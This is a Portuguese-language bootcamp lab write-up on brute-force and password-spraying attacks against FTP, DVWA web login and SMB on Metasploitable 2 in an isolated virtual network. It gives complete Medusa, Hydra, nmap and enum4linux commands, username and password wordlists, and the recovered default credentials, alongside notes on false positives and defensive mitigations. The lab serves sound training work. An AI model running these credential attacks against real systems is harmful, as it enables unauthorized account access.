# 🔐 Lab de Cibersegurança: Força Bruta e Password Spraying com Kali Linux + Medusa

## 🎯 Objetivo
Documentar a execução de um laboratório prático de cibersegurança ofensiva, simulando ataques de força bruta e *password spraying* contra serviços vulneráveis (FTP, Web e SMB) com Kali Linux e Medusa, em ambiente isolado e controlado. O projeto também registra **limitações reais das ferramentas** encontradas durante os testes — incluindo falsos positivos — e as lições aprendidas com elas.

## 🧪 Ambiente de Testes
Máquinas virtuais no VirtualBox, conectadas em rede interna isolada (**Host-Only**), sem acesso a redes externas, garantindo a ética dos testes.

| Máquina | Função | IP |
| :--- | :--- | :--- |
| **Kali Linux** | Atacante | `192.168.56.102` |
| **Metasploitable 2** | Alvo vulnerável | `192.168.56.101` |

## 🔍 Fase 1: Reconhecimento
Escaneamento com **Nmap** para identificar os serviços expostos:

```bash
nmap -p 21,80,445 192.168.56.101
```

**Resultado:** portas `21/tcp (ftp)`, `80/tcp (http)` e `445/tcp (microsoft-ds)` abertas.

## 📚 Wordlists utilizadas

**users.txt**
```
msfadmin
user
postgres
service
sys
tracy
lyle
admin
root
```

**passwords.txt**
```
123456
password
msfadmin
admin123
```

**users_smb.txt** (usuários enumerados via SMB)
```
msfadmin
user
postgres
service
sys
```
<img width="727" height="424" alt="image" src="https://github.com/user-attachments/assets/489d70ba-db53-432f-965c-6183890600c1" />


## 💥 Fase 2: Ataques Realizados

### 1. Força Bruta em FTP — ✅ Sucesso
Ataque direto ao serviço FTP com wordlist customizada.

```bash
medusa -h 192.168.56.101 -U users.txt -P passwords.txt -M ftp -t 4 -f
```

**Resultado:**
```
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```
<img width="1366" height="736" alt="image" src="https://github.com/user-attachments/assets/506a348b-ac4a-45e8-9434-73634c974361" />


### 2. Formulário Web (DVWA) — ⚠️ Jornada de tentativas e aprendizados

O ataque ao DVWA foi o cenário mais desafiador do lab e gerou aprendizados importantes sobre o comportamento das ferramentas.

**Tentativas 1 e 2 — parâmetros incorretos:**
```bash
medusa ... -M web-form -m COOKIE:"security=low; PHPSESSID=..."
medusa ... -M web-form -m HEADER:"Cookie: security=low; PHPSESSID=..."
```
Retorno: `WARNING: Invalid method: COOKIE.` / `Invalid method: HEADER.` e `ERROR: ... error code 302`.
O código **302** indica redirecionamento HTTP: sem uma sessão reconhecida, o DVWA redireciona de volta ao login. Pesquisa adicional identificou que o parâmetro correto do módulo `web-form` é **`CUSTOM-HEADER`**.

**Tentativa 3 — comando corrigido (falso positivo):**
```bash
medusa -h 192.168.56.101 -U users.txt -P passwords.txt -M web-form \
  -m FORM:"/dvwa/vulnerabilities/brute/index.php" \
  -m FORM-DATA:"get?username=^USER^&password=^PASS^&Login=Login" \
  -m DENY-SIGNAL:"Username and/or password incorrect." \
  -m CUSTOM-HEADER:"Cookie: security=low; PHPSESSID=<valor>"
```
Retorno: o Medusa reportou `ACCOUNT FOUND ... [SUCCESS]` para **todos os 9 usuários** com a senha `123456`.
**Validação manual no navegador provou que era um falso positivo:** a credencial real do DVWA é `admin` / `password`. O módulo `web-form` considera sucesso toda resposta que **não contém** a string de falha (`DENY-SIGNAL`); como as respostas recebidas (redirecionamentos/páginas sem a mensagem de erro) não continham essa string, todas as combinações foram marcadas como sucesso.

<img width="1342" height="598" alt="image" src="https://github.com/user-attachments/assets/8f4e0d09-60b3-4d42-9831-6d694d49b918" />


**Tentativa 4 — Hydra (erro de parsing):**
```bash
hydra -L users.txt -P passwords.txt 192.168.56.101 http-get-form \
  "/dvwa/vulnerabilities/brute/index.php:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect.:H=Cookie: security=low; PHPSESSID=<valor>"
```
Retorno: `[ERROR] optional parameters must have the format X:value`.
O caractere `:` presente no valor do header (`Cookie: ...`) entra em conflito com o delimitador de campos do módulo `http-get-form`, quebrando o parsing dos parâmetros.

<img width="1366" height="249" alt="image" src="https://github.com/user-attachments/assets/8ab40451-836f-47c0-89f7-1cb457a00689" />


**Análise técnica e como resolveria em cenário real:**
- Aplicações web com gerenciamento de sessão, redirecionamentos e (em níveis de segurança mais altos) tokens anti-CSRF exigem ferramentas que mantenham estado entre requisições.
- A abordagem correta seria **Burp Suite (Intruder)** ou um **script Python com `requests.Session()`**, extraindo e reenviando tokens/cookies a cada tentativa e validando o sucesso por conteúdo da resposta, não por ausência de string de erro.

### 3. Password Spraying em SMB — ✅ Sucesso
Técnica de testar **uma única senha** contra vários usuários, reduzindo risco de lockout e ruído nos logs.

```bash
enum4linux -U 192.168.56.101
medusa -h 192.168.56.101 -U users_smb.txt -p msfadmin -M smbnt
```

**Resultado:**
```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```
Os demais usuários (`user`, `postgres`, `service`, `sys`) retornaram falha — comportamento esperado e útil para documentar.
**Evidência:** `images/05-medusa-smb.png`

## 🛡️ Fase 3: Mitigações e Defesa (Blue Team)

| Serviço | Vulnerabilidade explorada | Mitigação recomendada |
| :--- | :--- | :--- |
| **FTP** | Credenciais fracas, sem bloqueio de tentativas | Substituir FTP por **SFTP**, implementar **Fail2Ban**, exigir senhas complexas |
| **SMB** | Enumeração de usuários e senhas padrão | Desativar **SMBv1**, restringir enumeração anônima, aplicar **lockout de conta** |
| **Web (DVWA)** | Login sem proteção contra automação | **Rate limiting**, **CAPTCHA** após falhas, **MFA** e tokens anti-CSRF |

**Recomendações gerais:**
- Monitoramento contínuo de logs (**SIEM**) com alertas para múltiplas falhas de login;
- Política de senhas fortes (mínimo 12 caracteres, com complexidade) e eliminação de credenciais padrão de fábrica;
- **Princípio do menor privilégio** para usuários e serviços.

## 🧠 Lições Aprendidas
1. **Falsos positivos existem:** o Medusa reportou sucesso para todas as contas no DVWA. Resultados de ferramentas devem ser **sempre validados manualmente** antes de serem reportados.
2. **Cada ferramenta tem sua sintaxe:** `COOKIE` e `HEADER` não existem no módulo `web-form` (o correto é `CUSTOM-HEADER`); no Hydra, o delimitador `:` conflita com headers que contêm `:`.
3. **Ferramentas genéricas têm limites contra aplicações web com sessão/redirect:** nesses casos, Burp Suite ou scripts dedicados são o caminho.
4. **Password spraying ≠ força bruta:** testar uma senha contra muitos usuários é mais discreto e eficaz quando há políticas de lockout.
5. **Documentar erros é parte do trabalho profissional:** entender *por que* algo falhou vale tanto quanto o sucesso.

## 📂 Estrutura do Repositório
```
.
├── README.md
├── wordlists/
│   ├── users.txt
│   ├── passwords.txt
│   └── users_smb.txt
└── images/
    ├── 03-medusa-ftp.png
    ├── 04-medusa-dvwa.png
    ├── 05-medusa-smb.png
    └── 06-hydra-erro.png
```


Projeto desenvolvido estritamente para fins educacionais, como parte do Bootcamp da DIO. Todos os testes foram realizados em ambiente virtual isolado (rede Host-Only), contra máquinas vulneráveis por design (Metasploitable 2 / DVWA), sem qualquer conexão com redes externas ou sistemas não autorizados.

---
*Desenvolvido por Nathália | Bootcamp DIO*
